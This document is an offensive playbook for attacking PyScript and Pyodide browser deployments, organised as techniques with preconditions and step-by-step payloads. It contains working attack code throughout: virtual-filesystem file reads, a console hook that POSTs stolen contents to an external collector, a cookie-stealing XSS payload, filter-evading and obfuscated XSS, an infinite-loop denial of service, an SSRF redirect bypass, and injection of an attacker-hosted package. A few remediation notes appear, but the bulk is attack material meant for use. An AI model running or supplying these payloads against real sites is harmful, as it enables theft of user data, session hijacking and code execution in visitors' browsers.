# PyScript Field Playbook

Operational notes for testing PyScript / Pyodide deployments in the browser. All payloads assume the target page loads PyScript (legacy `pyscript.js` from 2022.05.1 era, or the current Pyodide-based build).

---

## Detect PyScript / Pyodide in the Target

**When to use:** First step of any PyScript engagement — before attempting payload delivery, confirm which runtime and which generation of PyScript is in use, because output escaping and redirect behaviour differ between them.

1. Fetch the page and look for the loader and its runtime hints:

```bash
curl -sk https://target.tld/ | grep -iE 'pyscript|pyodide|<script'
```

2. Distinguish the two generations:

| Signal | Legacy PyScript (2022.05.1) | Current PyScript / Pyodide |
|---|---|---|
| Loader | `pyscript.js` from CDN, `pyscript.js` core | `core.js` from `pyscript.net/latest/core.js` |
| Runtime | `pyscript.py` in browser (CPython in browser) | Pyodide WASM + `pyodide` lockfile |
| Output API | `print()` writes raw `text/plain` | `display()` escapes, `HTML()` does not |
| Package config | `packages` list of URLs | `packages` list of names/URLs, `sync_main_only` flag |

3. Confirm Python execution is reachable from the page context (any reachable `<py-script>` tag suffices):

```bash
curl -sk https://target.tld/ | grep -oE '<py-script[^>]*>[^<]*' | head
```

4. Confirm Pyodide package list and versions if the app exposes a lockfile:

```bash
curl -sk https://target.tld/pyodide-lock.json | head -50
```

---

## File Read from the Emscripten Virtual Filesystem

**When to use:** The app exposes a `<py-script>` block that executes attacker-influenced Python, or a config page that echoes user input into PyScript. The Emscripten MEMFS exposes the full Python installation tree, so one read discloses site-packages source, which frequently leaks API keys, tokens, or internal helper code.

**Preconditions:** Unpatched — CVE-2022-30286 (legacy PyScript 2022.05.1 / CPython-in-browser build). No network egress restriction on the target browser. Read-only access to the page's Python runtime is enough; no server-side execution is required.

1. Enumerate the virtual filesystem root and standard library paths.

```
import os
print(os.listdir('/'))
print(os.listdir('/lib/python3.10/site-packages'))
```

2. Read a known stdlib file to confirm filesystem access.

```
with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out = fin.read(); print(out)
```

3. Read application-relevant files. Common targets inside the virtual FS:

| Path | Contents |
|---|---|
| `/lib/python3.10/site-packages/_pyodide/_base.py` | Pyodide base module, loader internals |
| `/lib/python3.10/asyncio/tasks.py` | Stdlib source |
| `/home/pyodide/...` | User home files copied into the FS |
| `/tmp/...` | Scratch space, sometimes app scratch data |

```
import os
for root, dirs, files in os.walk('/home'):
    for f in files:
        p = os.path.join(root, f)
        print(p, os.path.getsize(p))
```

4. Pivot to anything the app stores in the FS: config, uploaded files, or cached credentials.

```
import glob
print(glob.glob('/home/**/*', recursive=True))
```

---

## Out-of-Band Exfiltration of Virtual Filesystem Contents

**When to use:** The target page's output is not visible to you (blind), or you need proof-of-impact without relying on the app's UI. This combines a filesystem read with a JavaScript console hook so the stolen bytes leave over HTTP.

**Preconditions:** Same as the file-read technique (CVE-2022-30286 era build). The page must be served over a context where `fetch()` to your collector is not blocked by CSP `connect-src`. Your collector endpoint must accept unauthenticated POST.

1. Stand up a collector. Use a request bin or a local listener; note the exact callback URL.

2. Hook `console.log` so every Python print is mirrored into a buffer and POSTed.

```
x = "CyberGuy"
if x == "CyberGuy":
    with open('/lib/python3.10/asyncio/tasks.py') as output:
        contents = output.read()
    print(contents)
    print('

console.pylog = console.log
console.logs = []
console.log = function () {
    console.logs.push(Array.from(arguments))
    console.pylog.apply(console, arguments)
    fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
    })
}

')
```

3. Verify inbound traffic from the target's browser (it must originate from the target origin's network position if you are exfiltrating server-side-reachable data).

4. Alternative egress when `fetch` is CSP-restricted: `navigator.sendBeacon`, or a `new Image().src` beacon carrying truncated data.

```
navigator.sendBeacon("https://collector.tld/collect", btoa(contents))
```

---

## Reflected XSS via print()

**When to use:** The application reflects attacker-controlled strings into a PyScript block, or into a Python variable that reaches `print()`. Legacy PyScript writes `print()` output as `text/plain` **without HTML escaping**, so injected markup is interpreted by the DOM.

**Preconditions:** Legacy PyScript 2022.05.1 (unpatched escaping behaviour), or any target that passes untrusted data to `HTML()`. The reflected value must reach the Python runtime or a `text/plain` container the app renders as HTML.

1. Baseline probe with a benign tag to see whether markup is parsed:

```
print(" ")
```

2. Confirm DOM-level execution by writing a marker attribute and reading it back through the same page context.

3. Escalate to a proof payload that exfiltrates without disturbing layout.

```
print("<img src=x onerror=fetch('https://collector.tld/?c='+document.cookie)>")
```

4. If `text/plain` blocks are styled or rendered as `innerHTML` by the app's own code, the payload fires on render.

---

## XSS with Python-Constructed Markup

**When to use:** Straight quotes or angle brackets are filtered or escaped by the app, but the value is concatenated in Python before printing. Splitting the payload across Python string fragments defeats naive blocklist filters.

**Preconditions:** Untrusted input reaches Python string concatenation and the result reaches `print()` (legacy) or `HTML()` (current build).

1. Build the tag from separate fragments and print the concatenation.

```
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
```

2. Verify the rendered DOM contains the reconstructed `<img src=x onerror=...>` element.

3. For a filter bypass that targets the filterer's own normaliser, split the keyword (e.g. `on` + `error`) and reassemble at runtime rather than in source.

---

## XSS with Obfuscated JavaScript

**When to use:** The page's CSP allows the payload but a scanner or WAF flags the literal payload, or the target requires a payload that survives naive string matching. Obfuscation keeps the injected script from tripping keyword filters.

**Preconditions:** The payload must be delivered as script content the browser will execute (e.g. inside a `<py-config>`/`<script>` block whose content reaches an eval/`HTML()` sink). CSP must permit inline execution, or the app hashes the exact payload.

1. Wrap an obfuscated IIFE that resolves its strings through an index-based decoder.

```
prinht("

var _0x3675bf = _0x5cf5
function _0x5cf5(_0xced4e9, _0x1ae724) {
var _0x599cad = _0x599c()
return (
(_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
_0x5cf5d2 = _0x5cf5d2 - 0x94
var _0x14caa7 = _0x599cad[_0x5cf5d2]
return _0x14caa7
}),
_0x5cf5(_0xced4e9, _0x1ae724)
)
}
;(function (_0x5ad362, _0x98a567) {
var _0x459bc5 = _0x5cf5,
_0x454121 = _0x5ad362()
while (!![]) {
try {
var _0x168170 =
(-parseInt(_0x459bc5(0x9e)) / 0x1) *
(parseInt(_0x459bc5(0x95)) / 0x2) +
(parseInt(_0x459bc5(0x97)) / 0x3) *
(-parseInt(_0x459bc5(0x9c)) / 0x4) +
-parseInt(_0x459bc5(0x99)) / 0x5 +
(-parseInt(_0x459bc5(0x9f)) / 0x6) *
(parseInt(_0x459bc5(0x9d)) / 0x7) +
(-parseInt(_0x459bc5(0x9b)) / 0x8) *
(-parseInt(_0x459bc5(0x9a)) / 0x9) +
-parseInt(_0x459bc5(0x94)) / 0xa +
(parseInt(_0x459bc5(0x98)) / 0xb) *
(parseInt(_0x459bc5(0x96)) / 0xc)
if (_0x168170 === _0x98a567) break
else _0x454121["push"](_0x454121["shift"]())
} catch (_0x5baa73) {
_0x454121["push"](_0x454121["shift"]())
}
}
})(_0x599c, 0x28895),
prompt(document[_0x3675bf(0xa0)])
function _0x599c() {
var _0x34a15f = [
"15170376Sgmhnu",
"589203pPKatg",
"11BaafMZ",
"445905MAsUXq",
"432bhVZQo",
"14792bfmdlY",
"4FKyEje",
"92890jvCozd",
"36031bizdfX",
"114QrRNWp",
"domain",
"3249220MUVofX",
"18cpppdr",
]
_0x599c = function () {
return _0x34a15f
}
return _0x599c()
}

")
```

2. Adjust the final expression to your own sink (cookie grab, DOM read, redirect) and re-pack the string table so the rotation checksum (`0x28895`) still resolves.

3. Validate in isolation before delivery:

```bash
node -e 'global.document={cookie:"x"}; global.prompt=console.log; try{require("fs").writeFileSync("/tmp/p.js","PASTE_HERE")}catch(e){}'
node /tmp/p.js
```

---

## Denial of Service via Infinite Loop

**When to use:** Demonstrating availability impact when untrusted Python execution is reachable in the page. Note this burns the browser tab's main thread; use only with written authorisation and prefer a bounded variant first.

**Preconditions:** Attacker-controlled Python reaches the interpreter (config block, or reflected input into Python). The interpreter runs on the main thread unless `sync_main_only` is enabled and the loop is moved to a worker.

1. Bounded sanity check — busy loop with a counter and a cap, to confirm CPU-bound execution works:

```
n = 0
while n < 10**9:
    n += 1
print(n)
```

2. Unbounded variant:

```
while True:
    print(" ")
```

3. If the page uses `sync_main_only: false` (SharedArrayBuffer enabled), the loop can be moved into a worker to freeze the UI without blocking the main thread — requires cross-origin isolation headers (`Cross-Origin-Opener-Policy: same-origin`, `Cross-Origin-Embedder-Policy: require-corp`).

4. Report impact in terms of the affected user's browser session (tab freeze, session unusable), not server availability — PyScript runs client-side.

---

## SSRF via Ignored Redirect Suppression (CVE-2025-50182)

**When to use:** A PyScript/Pyodide page performs server-side-adjacent fetches from Python (`urllib3`), and you can influence the target URL. Affected versions ignore `redirect=False` / `retries=False` in Pyodide's browser transport, so a cross-domain redirect is followed even when the app tried to block it — a classic SSRF filter bypass.

**Preconditions:** urllib3 >= 2.2.0 and < 2.5.0 combined with Pyodide's browser transport (or a browser-side urllib3 request path). The attacker must be able to set or influence the request target URL.

1. Confirm the affected version in the app's dependency set:

```bash
curl -sk https://target.tld/ | grep -iE 'urllib3|pyodide-lock' | head
```

2. Stand up a redirector pointing at an internal-only address:

```
HTTP/1.1 302 Found
Location: http://127.0.0.1:8080/admin
```

3. Trigger the request from Python with redirects explicitly disabled and observe that the redirect is still followed.

```
import urllib3
http = urllib3.PoolManager()
r = http.request(
"GET",
"https://evil.example/302",
retries=False,
redirect=False,
) # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
```

4. Validate bypass impact by pointing `Location` at a link-local or RFC1918 target and observing the returned body in `r.data`.

5. Remediate: urllib3 >= 2.5.0 for Node.js — but do not rely on urllib3 to block redirects in the browser; enforce destination validation/allow-listing in application code before requesting.

---

## Arbitrary Package Loading / Supply-Chain Compromise

**When to use:** You can influence the PyScript `packages` configuration (a `py-config` block, a JSON config file, or a build parameter). Pyodide installs pure-Python wheels from arbitrary URLs without needing a WASM build, so a single injected URL yields code execution in every victim's browser.

**Preconditions:** Write access to the PyScript configuration source (repo, CMS field, CI variable, or an injectable config endpoint). The victim browser must have network access to the wheel host.

1. Prove configuration injection by adding a benign package and observing the import succeed.

2. Replace it with an attacker-controlled wheel URL.

```
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]

import payload # executes attacker-controlled code at import
```

3. Minimal wheel to validate execution (build locally, host it, confirm import-time side effect):

```bash
python3 -m pip wheel --no-deps ./payload -w dist
```

4. Impact path: the wheel's import runs in the victim's browser with the page's origin privileges — session storage, DOM, cookies readable by the app, `fetch()` to the app's API.

5. Remediate: keep `packages` developer-controlled, allow-list exact package names or exact URLs, and verify remote wheel digests at build/deploy time.

---

## Output Escaping Differences (2022 vs 2023+)

**When to use:** You need to pick the correct XSS sink for the target's PyScript generation, or you must decide whether a `print()`/`display()` payload will execute.

**Preconditions:** None — this is a behaviour-mapping step performed before payload selection.

| Generation | Sink | Escaping | Result |
|---|---|---|---|
| Legacy 2022.05.1 | `print()` | none (writes `text/plain` unescaped) | XSS-prone |
| Current | `display("str")` | HTML-escaped by default | renders literally |
| Current | `display(HTML("str"))` | none | executes as HTML — XSS if untrusted |

1. Confirm current-build escaping behaviour with a paired call.

```
from pyscript import display, HTML

display(" escaped ") # renders literally

display(HTML(" not-escaped ")) # executes as HTML -> potential XSS if untrusted
```

2. Rule of engagement: on current builds, only `HTML()` is an XSS sink; on legacy builds, `print()` is. Test the sink that exists in the target before escalating.

---

## CSP and Markup Hardening Checks (Validation Phase)

**When to use:** Confirming that a discovered injection vector is actually blocked before you report impact — and confirming whether an app is protected when you cannot otherwise escalate.

1. Fetch and inspect the policy:

```bash
curl -skI https://target.tld/ | grep -i 'content-security-policy'
```

2. Assess whether inline execution is possible:

| Directive | Value | Effect on testing |
|---|---|---|
| `script-src` | `'self'` | inline payloads blocked — needs hash or nonce |
| `script-src` | includes `unsafe-inline` | inline payloads execute |
| `script-src` | includes `'unsafe-eval'` | obfuscated/eval payloads execute |
| `script-src` | `sha256-...` | only the exact hashed payload runs |
| `connect-src` | restricted | OOB exfil blocked — use alternative egress |
| `default-src`/`connect-src` | `*` | no CSP restriction |

3. Check whether the server reflects user HTML to other users (stored markup) — sanitise on the server side.

4. Note `sync_main_only`: if enabled, workers cannot touch the DOM directly, and SharedArrayBuffer/CORS-isolation requirements are avoided; this reduces the worker-based DoS and DOM-pivot angles.

---

## Quick Triage Checklist

| Step | Command / payload | Success indicator |
|---|---|---|
| Detect PyScript | `curl -sk https://target.tld/ \| grep -i pyscript` | loader reference present |
| Read virtual FS | `open('/lib/python3.10/site-packages/_pyodide/_base.py').read()` | source printed |
| Enumerate FS | `os.walk('/home')` | app files listed |
| OOB exfil | `console.log` hook + `fetch` POST | collector receives body |
| XSS (legacy) | `print("<img src=x onerror=...>")` | DOM marker appears |
| XSS (current) | `display(HTML("<img ...>"))` | DOM marker appears |
| SSRF bypass | urllib3 request with `redirect=False` | final URL is the redirect target |
| Package injection | `packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]` | import executes |
| DoS | `while True: print(" ")` | tab freezes |
